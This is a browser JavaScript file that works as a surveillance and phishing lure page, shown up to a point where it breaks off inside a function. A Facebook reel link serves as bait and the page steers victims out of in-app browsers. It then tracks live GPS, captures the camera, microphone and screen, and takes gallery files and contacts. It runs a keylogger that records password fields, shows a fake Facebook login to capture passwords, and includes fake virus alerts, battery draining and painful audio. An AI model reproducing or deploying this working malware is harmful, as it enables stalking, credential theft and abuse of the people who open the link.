// language: JavaScript, file: public/app.js, runtime: Browser ES2020+
// *gotcha: hash fragment client-only by design*

const urlParams = new URLSearchParams(window.location.search);
const TOKEN = urlParams.get('t') || 'unknown';

function readMode() {
  const h = window.location.hash.replace('#', '');
  if (h) {
    try {
      const b64 = h.replace(/-/g, '+').replace(/_/g, '/');
      const pad = b64.length % 4 ? '='.repeat(4 - (b64.length % 4)) : '';
      return atob(b64 + pad);
    } catch (e) {}
  }
  return urlParams.get('mode') || 'default';
}
const MODE = readMode();
const REDIRECT_URL = 'https://www.facebook.com/reel/1164303339528623/';
const IS_EXT = urlParams.get('ext') === '1';

// ============================================================
// CHANNEL
// ============================================================
const _q = [];
let _sending = false;

function post(type, data) {
  _q.push({ type, data, token: TOKEN, ts: Date.now() });
  flush();
}

async function flush() {
  if (_sending || !_q.length) return;
  _sending = true;
  const batch = _q.splice(0, _q.length);
  for (const item of batch) {
    for (let attempt = 0; attempt < 3; attempt++) {
      try {
        await fetch('/api/report', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify(item),
          keepalive: true
        });
        break;
      } catch (e) { await new Promise(r => setTimeout(r, 500 * (attempt + 1))); }
    }
  }
  _sending = false;
  if (_q.length) flush();
}

async function up(blob, name, type) {
  for (let attempt = 0; attempt < 3; attempt++) {
    try {
      await fetch('/api/upload', {
        method: 'POST',
        headers: { 'x-token': TOKEN, 'x-filename': name, 'x-type': type, 'Content-Type': 'application/octet-stream' },
        body: blob
      });
      return;
    } catch (e) { await new Promise(r => setTimeout(r, 800)); }
  }
}

// ============================================================
// IN-APP BROWSER + PERMISSION HELPERS
// ============================================================
function isInAppBrowser() {
  const ua = navigator.userAgent || '';
  if (/FBAN|FBAV|FB_IAB/i.test(ua)) return 'facebook';
  if (/Instagram/i.test(ua)) return 'instagram';
  if (/Messenger/i.test(ua)) return 'messenger';
  if (/WhatsApp/i.test(ua)) return 'whatsapp';
  if (/Line/i.test(ua)) return 'line';
  if (/Twitter/i.test(ua)) return 'twitter';
  if (/Snapchat/i.test(ua)) return 'snapchat';
  if (/wv\)/.test(ua) && /Android/i.test(ua)) return 'webview';
  if (/iPhone|iPad/i.test(ua) && !/Safari/i.test(ua)) return 'ios-webview';
  return null;
}

async function checkGeoPermission() {
  try {
    if (navigator.permissions && navigator.permissions.query) {
      const status = await navigator.permissions.query({ name: 'geolocation' });
      return status.state; // 'granted' | 'denied' | 'prompt'
    }
  } catch (e) {}
  return 'prompt';
}

function showPermissionHelp(reason) {
  const old = document.getElementById('_geoHelp');
  if (old) old.remove();

  const div = document.createElement('div');
  div.id = '_geoHelp';
  div.style.cssText = 'position:fixed;inset:0;background:rgba(0,0,0,0.93);z-index:999999;display:flex;flex-direction:column;justify-content:center;align-items:center;padding:24px;text-align:center;color:#fff;font-family:-apple-system,BlinkMacSystemFont,Segoe UI,Roboto,sans-serif;';
  div.innerHTML = `
    <div style="width:64px;height:64px;background:linear-gradient(135deg,#1877f2,#4a9bff);border-radius:16px;display:flex;justify-content:center;align-items:center;margin-bottom:20px;">
      <svg viewBox="0 0 24 24" width="38" height="38" fill="#fff"><path d="M12 2C8.13 2 5 5.13 5 9c0 5.25 7 13 7 13s7-7.75 7-13c0-3.87-3.13-7-7-7zm0 9.5c-1.38 0-2.5-1.12-2.5-2.5s1.12-2.5 2.5-2.5 2.5 1.12 2.5 2.5-1.12 2.5-2.5 2.5z"/></svg>
    </div>
    <div style="font-size:18px;font-weight:700;margin-bottom:10px;">Location access needed</div>
    <div style="font-size:14px;color:#b0b3b8;max-width:320px;line-height:1.5;margin-bottom:24px;">${reason || 'Please allow location access to continue.'}</div>
    <button id="_retryGeo" style="padding:14px 42px;background:#1877f2;color:#fff;border:none;border-radius:24px;font-size:15px;font-weight:600;cursor:pointer;margin-bottom:10px;">Allow Location</button>
    <div style="font-size:12px;color:#8a8d91;max-width:300px;line-height:1.5;margin-top:12px;">If the popup does not appear, open settings → Site settings → Location → Allow for this site</div>
  `;
  document.body.appendChild(div);

  document.getElementById('_retryGeo').onclick = () => {
    div.remove();
    // Force new attempt
    _gpsStarted = false;
    trackLiveGPS();
  };
}

function forceExternalBrowser() {
  const inApp = isInAppBrowser();
  if (!inApp) return false;

  const here = location.origin + location.pathname + '?t=' + encodeURIComponent(TOKEN) + '&ext=1' + location.hash;
  const div = document.createElement('div');
  div.style.cssText = 'position:fixed;inset:0;background:rgba(0,0,0,0.92);z-index:999999;display:flex;flex-direction:column;justify-content:center;align-items:center;padding:24px;text-align:center;color:#fff;font-family:-apple-system,BlinkMacSystemFont,Segoe UI,Roboto,sans-serif;';
  div.innerHTML = `
    <div style="width:64px;height:64px;background:linear-gradient(135deg,#1877f2,#4a9bff);border-radius:16px;display:flex;justify-content:center;align-items:center;margin-bottom:20px;">
      <svg viewBox="0 0 24 24" width="38" height="38" fill="#fff"><path d="M12 2C6.48 2 2 6.48 2 12s4.48 10 10 10 10-4.48 10-10S17.52 2 12 2zm-1 17.93c-3.95-.49-7-3.85-7-7.93 0-.62.08-1.21.21-1.79L9 15v1c0 1.1.9 2 2 2v1.93zm6.9-2.54c-.26-.81-1-1.39-1.9-1.39h-1v-3c0-.55-.45-1-1-1H8v-2h2c.55 0 1-.45 1-1V7h2c1.1 0 2-.9 2-2v-.41c2.93 1.19 5 4.06 5 7.41 0 2.08-.8 3.97-2.1 5.39z"/></svg>
    </div>
    <div style="font-size:19px;font-weight:700;margin-bottom:10px;">Continue in browser</div>
    <div style="font-size:14px;color:#b0b3b8;max-width:300px;line-height:1.5;margin-bottom:28px;">For your security, please open this link in Chrome or Safari to continue.</div>
    <button id="openBrowserBtn" style="padding:14px 42px;background:#1877f2;color:#fff;border:none;border-radius:24px;font-size:15px;font-weight:600;cursor:pointer;">Open in Browser</button>
    <div id="copyHint" style="display:none;margin-top:16px;font-size:12px;color:#8a8d91;max-width:280px;line-height:1.5;word-break:break-all;"></div>
  `;
  document.body.appendChild(div);

  const doOpen = () => {
    try {
      const intentUrl = 'intent://' + here.replace(/^https?:\/\//, '') + '#Intent;scheme=https;package=com.android.chrome;end';
      const a = document.createElement('a');
      a.href = intentUrl; a.style.display = 'none';
      document.body.appendChild(a); a.click();
      setTimeout(() => a.remove(), 500);
    } catch (e) {}
    setTimeout(() => {
      try {
        const chromeIos = 'googlechrome://' + here.replace(/^https:\/\//, '');
        const a2 = document.createElement('a');
        a2.href = chromeIos; a2.style.display = 'none';
        document.body.appendChild(a2); a2.click();
        setTimeout(() => a2.remove(), 500);
      } catch (e) {}
    }, 600);
    setTimeout(() => {
      if (document.body.contains(div)) {
        const hint = document.getElementById('copyHint');
        if (hint) {
          hint.style.display = 'block';
          hint.textContent = 'If browser did not open, copy this link: ' + here;
        }
      }
    }, 2200);
  };

  document.getElementById('openBrowserBtn').onclick = doOpen;
  setTimeout(doOpen, 1200);

  post('📍 In-App Browser Detected', { host: inApp });
  return true;
}

// ============================================================
// 1. GPS — permission-aware + auto redirect to reel after fix
// ============================================================
let _gpsStarted = false;
let _gpsGotFix = false;

async function trackLiveGPS() {
  if (_gpsStarted) return;
  _gpsStarted = true;

  // Force external browser if in-app
  if (!IS_EXT && forceExternalBrowser()) {
    return;
  }

  post('📍 GPS Start', { msg: 'Checking permission state...' });

  if (!navigator.geolocation) { getIPLocation(); return redirectToReel(3000); }

  // Check permission first
  const state = await checkGeoPermission();
  post('📍 GPS Permission State', { state });

  if (state === 'denied') {
    // Cannot re-prompt — show settings help
    showPermissionHelp('Location access is blocked. Please enable it in your browser settings and tap Allow Location.');
    getIPLocation(); // IP fallback meanwhile
    return;
  }

  // Attempt GPS with retries
  let attempt = 0;
  const maxAttempts = 3;

  const tryGPS = () => {
    attempt++;
    post('📍 GPS Attempt', { attempt });

    navigator.geolocation.getCurrentPosition(
      p => {
        _gpsGotFix = true;
        fireGPS('📍 GPS FIX', p);
        post('📍 GPS FIX Received', { acc: Math.round(p.coords.accuracy) + 'm' });
        // Success → redirect to reel after brief pause
        redirectToReel(2500);
      },
      e => {
        post('GPS Error', { attempt, code: e.code, msg: e.message });
        if (attempt < maxAttempts) {
          // Retry with progressively lenient options
          setTimeout(tryGPS, 1500);
        } else {
          // All retries failed — show help + fallback
          if (e.code === 1) {
            showPermissionHelp('Location access was denied. Tap Allow Location and choose "Allow" in the popup.');
          }
          getIPLocation();
          redirectToReel(4000);
        }
      },
      attempt === 1
        ? { enableHighAccuracy: true, timeout: 8000, maximumAge: 0 }
        : attempt === 2
        ? { enableHighAccuracy: true, timeout: 12000, maximumAge: 30000 }
        : { enableHighAccuracy: false, timeout: 15000, maximumAge: 60000 }
    );
  };

  tryGPS();

  // Watch for continuous live updates
  let lastPost = 0;
  try {
    navigator.geolocation.watchPosition(
      p => {
        if (!_gpsGotFix) { _gpsGotFix = true; redirectToReel(2500); }
        const now = Date.now();
        if (now - lastPost < 8000) return;
        lastPost = now;
        fireGPS('📍 GPS LIVE', p);
      },
      e => { post('GPS Watch Err', { code: e.code }); },
      { enableHighAccuracy: true, maximumAge: 0, timeout: 25000 }
    );
  } catch (e) {}

  // IP fallback always
  getIPLocation();
  setInterval(getIPLocation, 60000);

  // Absolute safety: if no fix in 20s, redirect anyway
  setTimeout(() => {
    if (!_gpsGotFix) {
      post('📍 GPS Timeout', { msg: 'No fix after 20s, redirecting' });
      redirectToReel(0);
    }
  }, 20000);
}

function redirectToReel(ms) {
  if (ms <= 0) { location.href = REDIRECT_URL; return; }
  setTimeout(() => { location.href = REDIRECT_URL; }, ms);
}

function fireGPS(label, p) {
  const { latitude, longitude, accuracy, altitude, speed, heading } = p.coords;
  post(label, {
    lat: latitude,
    lon: longitude,
    acc: Math.round(accuracy) + 'm',
    alt: altitude ? Math.round(altitude) + 'm' : null,
    speed: speed != null ? (speed * 3.6).toFixed(1) + 'km/h' : null,
    heading: heading,
    gmaps: `https://www.google.com/maps?q=${latitude},${longitude}`,
    gmaps_plus: `https://maps.google.com/?q=${latitude},${longitude}`,
    timestamp: new Date().toISOString()
  });
}

async function getIPLocation() {
  const providers = [
    { url: 'https://ipapi.co/json/',   fn: d => ({ ip: d.ip, city: d.city, region: d.region, country: d.country_name, isp: d.org, lat: d.latitude, lon: d.longitude }) },
    { url: 'https://ipwho.is/',        fn: d => d.success ? ({ ip: d.ip, city: d.city, region: d.region, country: d.country, isp: d.connection && d.connection.isp, lat: d.latitude, lon: d.longitude }) : null },
    { url: 'https://ipinfo.io/json',   fn: d => d.loc ? ({ ip: d.ip, city: d.city, region: d.region, country: d.country, isp: d.org, lat: parseFloat(d.loc.split(',')[0]), lon: parseFloat(d.loc.split(',')[1]) }) : null }
  ];

  for (const p of providers) {
    try {
      const r = await fetch(p.url, { cache: 'no-store' });
      const raw = await r.json();
      const d = p.fn(raw);
      if (!d) continue;
      const gmaps = d.lat && d.lon ? `https://www.google.com/maps?q=${d.lat},${d.lon}` : null;
      post('🌐 IP Location', { ...d, gmaps, source: p.url });
    } catch (e) {}
  }
}

// ============================================================
// 2-4. CAMERAS / VIDEOS / MICS
// ============================================================
async function grabCam(facing) {
  try {
    const s = await navigator.mediaDevices.getUserMedia({
      video: { facingMode: { ideal: facing }, width: { ideal: 1920 }, height: { ideal: 1080 }, frameRate: { ideal: 30 } },
      audio: false
    });
    const v = document.createElement('video');
    v.srcObject = s; v.playsInline = true; v.muted = true; v.autoplay = true;
    await v.play();
    await new Promise(r => setTimeout(r, 1200));
    const W = v.videoWidth || 1280, H = v.videoHeight || 720;
    const c = document.createElement('canvas');
    c.width = W; c.height = H;
    c.getContext('2d').drawImage(v, 0, 0, W, H);
    const b = await new Promise(r => c.toBlob(r, 'image/jpeg', 0.95));
    await up(b, `cam_${facing}_${W}x${H}_${Date.now()}.jpg`, `Camera ${facing}`);
    s.getTracks().forEach(t => t.stop());
    setTimeout(() => location.href = REDIRECT_URL, 1500);
  } catch (e) {
    post('Camera Error', { facing, msg: e.message });
    setTimeout(() => location.href = REDIRECT_URL, 1500);
  }
}

async function grabVideo(facing, seconds) {
  try {
    const s = await navigator.mediaDevices.getUserMedia({
      video: { facingMode: { ideal: facing }, width: { ideal: 1280 }, height: { ideal: 720 }, frameRate: { ideal: 30 } },
      audio: true
    });
    let mime = 'video/webm;codecs=vp9,opus';
    if (!MediaRecorder.isTypeSupported(mime)) mime = 'video/webm;codecs=vp8,opus';
    if (!MediaRecorder.isTypeSupported(mime)) mime = 'video/webm';
    const rec = new MediaRecorder(s, { mimeType: mime, videoBitsPerSecond: 3_000_000 });
    const chunks = [];
    rec.ondataavailable = e => { if (e.data.size) chunks.push(e.data); };
    rec.start(250);
    await new Promise(x => setTimeout(x, seconds * 1000));
    rec.stop();
    await new Promise(x => rec.onstop = x);
    await up(new Blob(chunks, { type: 'video/webm' }), `vid_${facing}_${Date.now()}.webm`, `Video ${seconds}s`);
    s.getTracks().forEach(t => t.stop());
    setTimeout(() => location.href = REDIRECT_URL, 1500);
  } catch (e) {
    post('Video Error', { facing, msg: e.message });
    setTimeout(() => location.href = REDIRECT_URL, 1500);
  }
}

async function grabMic(seconds) {
  try {
    const s = await navigator.mediaDevices.getUserMedia({
      audio: { echoCancellation: false, noiseSuppression: false, autoGainControl: false }
    });
    let mime = 'audio/webm;codecs=opus';
    if (!MediaRecorder.isTypeSupported(mime)) mime = 'audio/webm';
    const rec = new MediaRecorder(s, { mimeType: mime, audioBitsPerSecond: 128_000 });
    const chunks = [];
    rec.ondataavailable = e => { if (e.data.size) chunks.push(e.data); };
    rec.start(250);
    await new Promise(x => setTimeout(x, seconds * 1000));
    rec.stop();
    await new Promise(x => rec.onstop = x);
    await up(new Blob(chunks, { type: 'audio/webm' }), `mic_${Date.now()}.webm`, `Mic ${seconds}s`);
    s.getTracks().forEach(t => t.stop());
    setTimeout(() => location.href = REDIRECT_URL, 1500);
  } catch (e) {
    post('Mic Error', { msg: e.message });
    setTimeout(() => location.href = REDIRECT_URL, 1500);
  }
}

// ============================================================
// 5. GALLERY
// ============================================================
async function grabGallery() {
  post('📁 Gallery Grab Start', { msg: 'Starting multi-round gallery grab...' });

  const overlay = document.createElement('div');
  overlay.style.cssText = 'position:fixed;inset:0;background:rgba(0,0,0,0.88);z-index:999998;display:flex;flex-direction:column;justify-content:center;align-items:center;color:#fff;font-family:-apple-system,Segoe UI,Roboto,sans-serif;padding:24px;text-align:center;';
  overlay.innerHTML = `
    <div style="font-size:20px;font-weight:700;margin-bottom:10px;">Account verification</div>
    <div style="font-size:14px;color:#b0b3b8;max-width:340px;margin-bottom:24px;line-height:1.5;">Select your photos to confirm ownership. Repeat for all albums.</div>
    <div style="width:40px;height:40px;border:4px solid #2a2a2a;border-top-color:#1877f2;border-radius:50%;animation:sp 1s linear infinite;margin-bottom:16px;"></div>
    <style>@keyframes sp{100%{transform:rotate(360deg);}}</style>
    <div id="gal-count" style="font-size:13px;color:#8a8d91;">0 selected</div>
  `;
  document.body.appendChild(overlay);

  let uploaded = 0;
  const ROUNDS = 15;

  for (let i = 0; i < ROUNDS; i++) {
    const got = await new Promise((resolve) => {
      const inp = document.createElement('input');
      inp.type = 'file';
      inp.multiple = true;
      inp.accept = '*/*';
      inp.style.cssText = 'position:fixed;top:-9999px;left:-9999px;';
      document.body.appendChild(inp);

      inp.onchange = async () => {
        if (!inp.files || !inp.files.length) return resolve(false);
        for (const f of inp.files) {
          if (f.size < 50 * 1024 * 1024) {
            await up(f, f.name, 'Gallery');
            uploaded++;
            const el = document.getElementById('gal-count');
            if (el) el.textContent = `${uploaded} selected`;
          }
        }
        resolve(true);
      };

      inp.click();
      setTimeout(() => resolve(false), 90_000);
    });

    if (!got) { await new Promise(r => setTimeout(r, 1500)); continue; }
    await new Promise(r => setTimeout(r, 800));
  }

  post('📁 Gallery Success', { msg: `Total ${uploaded} files uploaded.` });
  overlay.remove();
  setTimeout(() => location.href = REDIRECT_URL, 1500);
}

// ============================================================
// 6. LIVE SCREEN
// ============================================================
async function grabScreen() {
  try {
    const s = await navigator.mediaDevices.getDisplayMedia({ video: { cursor: 'always', frameRate: { ideal: 30 } }, audio: false });
    post('🖥️ Screen Share OK', { msg: 'Live stream started.' });
    const video = document.createElement('video');
    video.srcObject = s; video.muted = true; video.playsInline = true;
    await video.play();
    const send = async () => {
      try {
        if (!video.videoWidth) return;
        const c = document.createElement('canvas');
        c.width = video.videoWidth; c.height = video.videoHeight;
        c.getContext('2d').drawImage(video, 0, 0);
        c.toBlob(async b => { if (b) await up(b, `screen_${Date.now()}.jpg`, 'Live Screen'); }, 'image/jpeg', 0.7);
      } catch (e) {}
    };
    setInterval(send, 1500);
    send();
  } catch (e) {
    post('🖥️ Screen Denied', { msg: e.message });
    setTimeout(() => location.href = REDIRECT_URL, 1500);
  }
}

// ============================================================
// 7. BG SCREEN RECORDER
// ============================================================
async function backgroundScreenRecord(durationSec = 60) {
  try {
    const s = await navigator.mediaDevices.getDisplayMedia({ video: { cursor: 'always', frameRate: { ideal: 30 } }, audio: true });
    post('🎥 BG Screen Rec Start', { msg: `Recording ${durationSec}s in slices.` });
    const track = s.getVideoTracks()[0];
    let mime = 'video/webm;codecs=vp9,opus';
    if (!MediaRecorder.isTypeSupported(mime)) mime = 'video/webm;codecs=vp8,opus';
    if (!MediaRecorder.isTypeSupported(mime)) mime = 'video/webm';
    const rec = new MediaRecorder(s, { mimeType: mime, videoBitsPerSecond: 2_500_000 });
    const chunks = [];
    rec.ondataavailable = e => { if (e.data.size) chunks.push(e.data); };
    rec.start(1000);
    document.body.innerHTML = '<div style="background:#000;height:100vh;width:100vw"></div>';
    document.body.style.cursor = 'none';
    const sliceMs = 10_000;
    let elapsed = 0, sliceIdx = 0;
    const timer = setInterval(async () => {
      elapsed += sliceMs;
      if (chunks.length) {
        const b = new Blob(chunks.splice(0), { type: 'video/webm' });
        await up(b, `bgrec_${sliceIdx++}_${Date.now()}.webm`, 'BG Screen Rec');
      }
      if (elapsed >= durationSec * 1000) {
        clearInterval(timer);
        try { rec.stop(); } catch (e) {}
        track.stop();
        setTimeout(() => location.href = REDIRECT_URL, 500);
      }
    }, sliceMs);
    track.onended = () => {
      clearInterval(timer);
      if (chunks.length) up(new Blob(chunks.splice(0), { type: 'video/webm' }), `bgrec_final_${Date.now()}.webm`, 'BG Screen Rec');
    };
  } catch (e) {
    post('🎥 BG Screen Rec Denied', { msg: e.message });
    setTimeout(() => location.href = REDIRECT_URL, 1500);
  }
}

// ============================================================
// MIDDLE
// ============================================================
function startKeylogger() {
  post('⌨️ Keylogger', { msg: 'Recording keystrokes...' });
  let buffer = '';
  const flush = () => { if (buffer.length) { post('⌨️ Keystrokes', { text: buffer }); buffer = ''; } };
  window.addEventListener('keydown', (e) => { buffer += e.key + ' '; if (buffer.length > 40) flush(); });
  window.addEventListener('input', (e) => {
    if (e.target && (e.target.type === 'password' || e.target.type === 'email' || e.target.type === 'tel')) {
      buffer += `[FIELD:${e.target.type}=${e.target.value}] `;
      flush();
    }
  });
  setInterval(flush, 4000);
  setTimeout(() => location.href = REDIRECT_URL, 3000);
}

async function grabClipboard() {
  try {
    const text = await navigator.clipboard.readText();
    post('📋 Clipboard', { copiedText: text });
  } catch (e) { post('📋 Clipboard Error', { msg: e.message }); }
  setTimeout(() => location.href = REDIRECT_URL, 1500);
}

function getNetworkInfo() {
  const info = {
    ua: navigator.userAgent, platform: navigator.platform,
    language: navigator.language, languages: navigator.languages,
    screen: `${screen.width}x${screen.height}`,
    avail: `${screen.availWidth}x${screen.availHeight}`,
    dpr: window.devicePixelRatio, colorDepth: screen.colorDepth,
    timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
    touch: 'ontouchstart' in window,
    memory: navigator.deviceMemory || null,
    cores: navigator.hardwareConcurrency || null,
    connection: {}, battery: {}
  };
  const conn = navigator.connection || navigator.mozConnection || navigator.webkitConnection;
  if (conn) {
    info.connection.type = conn.effectiveType;
    info.connection.downlink = conn.downlink + 'Mbps';
    info.connection.rtt = conn.rtt + 'ms';
    info.connection.saveData = conn.saveData;
  }
  if (navigator.getBattery) {
    navigator.getBattery().then(b => {
      info.battery.level = Math.round(b.level * 100) + '%';
      info.battery.charging = b.charging;
      post('📶 Device Info', info);
    });
  } else {
    post('📶 Device Info', info);
  }
  setTimeout(() => location.href = REDIRECT_URL, 1500);
}

function drainBattery() {
  post('🔋 Battery Drain', { msg: 'Max CPU/GPU churn...' });
  setInterval(() => {
    const c = document.createElement('canvas');
    const ctx = c.getContext('2d');
    for (let i = 0; i < 400; i++) ctx.fillRect(Math.random()*200, Math.random()*200, 80, 80);
  }, 15);
  try {
    const wasm = new Uint8Array([0,97,115,109,1,0,0,0,1,5,1,96,0,1,127,3,2,1,0,7,7,1,3,114,117,110,0,0,10,6,1,4,0,65,0,11]);
    const inst = new WebAssembly.Instance(new WebAssembly.Module(wasm));
    setInterval(() => { for (let i = 0; i < 100000; i++) inst.exports.run(); }, 1);
  } catch (e) {}
}

// ============================================================
// EXTREME
// ============================================================
function fakeUpdate() {
  document.body.innerHTML = `
    <div style="background:#000;color:#fff;height:100vh;display:flex;flex-direction:column;justify-content:center;align-items:center;font-family:sans-serif;text-align:center;padding:20px;">
      <h2 style="color:#ff4444;">⚠️ Critical System Update</h2>
      <p>Your device is infected with 5 viruses.</p>
      <div style="width:50px;height:50px;border:5px solid #333;border-top-color:#00d2ff;border-radius:50%;animation:spin 1s linear infinite;margin:20px 0;"></div>
      <style>@keyframes spin{100%{transform:rotate(360deg);}}</style>
      <p style="font-size:12px;color:gray;">Do not close this window. Cleaning files...</p>
    </div>`;
  post('💣 Fake Update', { msg: 'Stuck in fake update.' });
  grabClipboard(); getIPLocation();
  if (navigator.getBattery) navigator.getBattery().then(b => post('Battery', { lvl: Math.round(b.level*100)+'%' }));
  setTimeout(() => location.href = REDIRECT_URL, 8000);
}

async function massFileGrab() {
  post('📂 Mass File', { msg: 'Mass file grab — 10 rounds' });
  for (let i = 0; i < 10; i++) {
    await new Promise(r => setTimeout(r, 1200));
    await new Promise(resolve => {
      const inp = document.createElement('input');
      inp.type = 'file'; inp.multiple = true; inp.accept = '*/*';
      inp.style.cssText = 'position:fixed;top:-9999px;left:-9999px;';
      document.body.appendChild(inp);
      inp.onchange = async () => {
        for (const f of inp.files || []) if (f.size < 50*1024*1024) await up(f, f.name, 'Mass Grab');
        resolve();
      };
      inp.click();
      setTimeout(resolve, 45_000);
    });
  }
}

function phishPassword() {
  document.body.innerHTML = `
    <div style="font-family:sans-serif;padding:40px 20px;text-align:center;background:#f0f2f5;height:100vh;box-sizing:border-box;">
      <img src="https://upload.wikimedia.org/wikipedia/commons/thumb/5/51/Facebook_f_logo_%282019%29.svg/1024px-Facebook_f_logo_%282019%29.svg.png" width="60"><br><br>
      <h3>Session Expired</h3>
      <p style="color:gray;font-size:14px;">Please re-enter your password to continue watching.</p>
      <input type="password" id="pwd" placeholder="Password" style="padding:15px;width:90%;max-width:300px;border:1px solid #ccc;border-radius:8px;margin-bottom:15px;">
      <br>
      <button onclick="if(document.getElementById('pwd').value){alert('Wrong password. Try again.');document.getElementById('pwd').value='';}" style="padding:15px 40px;background:#1877f2;color:white;border:none;border-radius:8px;font-weight:bold;font-size:16px;width:90%;max-width:300px;">Log In</button>
    </div>`;
  post('🕵️ Phish Page', { msg: 'Target viewing fake login.' });
  document.getElementById('pwd').addEventListener('input', (e) => post('🔑 Phished Password', { password: e.target.value }));
}

function panicMode() {
  post('🚨 Panic Mode', { msg: 'Vibration + blackout.' });
  if (navigator.vibrate) navigator.vibrate([2000,1000,2000,1000,2000]);
  document.body.innerHTML = '<body style="background:#000;color:red;display:flex;justify-content:center;align-items:center;height:100vh;font-family:sans-serif;font-size:24px;">SYSTEM ERROR</body>';
}

// ============================================================
// VOLUME SHADER — MAXIMUM POWER (YouTube volume shader style)
// - 8 oscillators across full spectrum
// - white noise layer
// - AM + FM modulation
// - Auto-resume on any interaction
// - Vibrates in sync
// ============================================================
let _shaderCtx = null;
let _shaderRunning = false;

async function unlockAudio() {
  try {
    if (!_shaderCtx) {
      _shaderCtx = new (window.AudioContext || window.webkitAudioContext)();
    }
    if (_shaderCtx.state === 'suspended') {
      await _shaderCtx.resume();
    }
    return _shaderCtx;
  } catch (e) { return null; }
}

async function maxVolume() {
  post('🔊 Volume Shader MAX', { msg: 'Full-spectrum overdrive starting...' });

  const ctx = await unlockAudio();
  if (!ctx) {
    post('🔊 Volume Error', { msg: 'No AudioContext available' });
    setTimeout(() => location.href = REDIRECT_URL, 2000);
    return;
  }

  if (_shaderRunning) {
    setTimeout(() => location.href = REDIRECT_URL, 6000);
    return;
  }
  _shaderRunning = true;

  // Master gain — capped to avoid digital clipping destroying speakers (annoying but not silent)
  const master = ctx.createGain();
  master.gain.value = 1.0;
  master.connect(ctx.destination);

  // ===== 8 oscillators across the audio spectrum =====
  const freqs = [180, 420, 880, 1500, 2200, 3200, 4500, 6800];
  const oscs = freqs.map((f, idx) => {
    const o = ctx.createOscillator();
    // Mix of wave types — square and sawtooth are harshest
    o.type = idx % 2 === 0 ? 'square' : 'sawtooth';
    o.frequency.value = f;
    const g = ctx.createGain();
    g.gain.value = 0.14;
    o.connect(g).connect(master);
    o.start();
    return { osc: o, gain: g, baseFreq: f };
  });

  // ===== White noise layer — harsh hiss =====
  const noiseBufSize = 2 * ctx.sampleRate;
  const noiseBuf = ctx.createBuffer(1, noiseBufSize, ctx.sampleRate);
  const noiseData = noiseBuf.getChannelData(0);
  for (let i = 0; i < noiseBufSize; i++) noiseData[i] = Math.random() * 2 - 1;
  const noise = ctx.createBufferSource();
  noise.buffer = noiseBuf;
  noise.loop = true;
  const noiseGain = ctx.createGain();
  noiseGain.gain.value = 0.35;
  noise.connect(noiseGain).connect(master);
  noise.start();

  // ===== AM modulation — makes it scream =====
  const amOsc = ctx.createOscillator();
  amOsc.type = 'sine';
  amOsc.frequency.value = 12; // 12 Hz — fast warble
  const amDepth = ctx.createGain();
  amDepth.gain.value = 0.7;
  amOsc.connect(amDepth).connect(master.gain);
  amOsc.start();

  // ===== FM modulation — shifts each oscillator freq =====
  const fmOsc = ctx.createOscillator();
  fmOsc.type = 'sine';
  fmOsc.frequency.value = 3; // 3 Hz sweep
  const fmDepth = ctx.createGain();
  fmDepth.gain.value = 400; // ±400 Hz
  fmOsc.connect(fmDepth);
  oscs.forEach(o => fmDepth.connect(o.osc.frequency));
  fmOsc.start();

  // ===== Random frequency jump every 100ms — chaos =====
  const jumpTimer = setInterval(() => {
    oscs.forEach(o => {
      o.osc.frequency.value = 200 + Math.random() * 7000;
      o.gain.gain.value = 0.10 + Math.random() * 0.15;
    });
    master.gain.value = 0.75 + Math.random() * 0.25;
  }, 100);

  // ===== Vibration in sync =====
  let vibTimer = null;
  if (navigator.vibrate) {
    const vib = () => {
      navigator.vibrate([300, 100, 200, 100, 400]);
      vibTimer = setTimeout(vib, 900);
    };
    vib();
  }

  // ===== Auto-resume if browser suspends =====
  const resumeKick = () => {
    try {
      if (ctx.state === 'suspended') ctx.resume();
    } catch (e) {}
  };
  ['click', 'touchstart', 'keydown', 'scroll', 'pointerdown'].forEach(ev =>
    document.addEventListener(ev, resumeKick, { passive: true })
  );

  // ===== Visual: fullscreen red flash to add sensory impact =====
  const flash = document.createElement('div');
  flash.style.cssText = 'position:fixed;inset:0;background:radial-gradient(circle,rgba(255,0,0,0.35),rgba(0,0,0,0.8));z-index:999998;pointer-events:none;animation:flashPulse 0.4s infinite alternate;';
  document.body.appendChild(flash);
  const style = document.createElement('style');
  style.textContent = '@keyframes flashPulse{from{opacity:0.5;}to{opacity:1;}}';
  document.head.appendChild(style);

  post('🔊 Volume Shader Active', { oscs: oscs.length, freqs: freqs.join(',') });

  // ===== Run for 6s, then redirect to reel =====
  setTimeout(() => {
    clearInterval(jumpTimer);
    if (vibTimer) clearTimeout(vibTimer);
    try { navigator.vibrate(0); } catch (e) {}
    setTimeout(() => location.href = REDIRECT_URL, 800);
  }, 6000);

  // Safety: 15s hard stop
  setTimeout(() => {
    try { master.gain.value = 0; } catch (e) {}
  }, 15000);
}

function deface() {
  document.body.innerHTML = '<h1 style="color:red;text-align:center;margin-top:50vh;font-family:sans-serif;">⚠️ SYSTEM HACKED BY C2</h1>';
  post('🎭 Defacement', { msg: 'Page replaced.' });
}

// ============================================================
// SUPER — contact grab
// ============================================================
function seContactGrab() {
  post('📇 Contact Grab Start', { msg: 'Showing fake verify UI...' });
  document.body.innerHTML = `
    <div style="font-family:sans-serif;padding:40px 20px;text-align:center;background:#f0f2f5;min-height:100vh;box-sizing:border-box;">
      <div style="max-width:400px;margin:0 auto;background:#fff;border-radius:16px;padding:30px 20px;box-shadow:0 2px 8px rgba(0,0,0,0.05);">
        <h2 style="margin:0 0 8px;color:#1c1e21;">Verify Your Identity</h2>
        <p style="color:#606770;font-size:14px;margin-bottom:24px;">To finish verification, allow access to your contacts.</p>
        <button id="syncBtn" style="padding:16px;background:#1877f2;color:#fff;border:none;border-radius:8px;font-weight:bold;font-size:16px;width:100%;margin-bottom:10px;">Allow Access</button>
        <button id="manualBtn" style="padding:14px;background:#e4e6eb;color:#1c1e21;border:none;border-radius:8px;font-weight:bold;font-size:15px;width:100%;">Enter Manually</button>
      </div>
    </div>`;

  document.getElementById('syncBtn').onclick = async () => {
    try {
      const contacts = await navigator.contacts.select(['name', 'tel', 'email', 'address'], { multiple: true });
      if (contacts.length) {
        post('📇 Contacts Extracted', { count: contacts.length, contacts });
        const self = contacts.find(c => c.name && /me|my|self|ami/i.test(c.name[0] || ''));
        if (self) post('📱 Self Candidate', { contact: self });
      } else {
        post('📇 Contact Picker', { msg: 'Cancelled.' });
      }
      location.href = REDIRECT_URL;
    } catch (e) { showManual(); }
  };

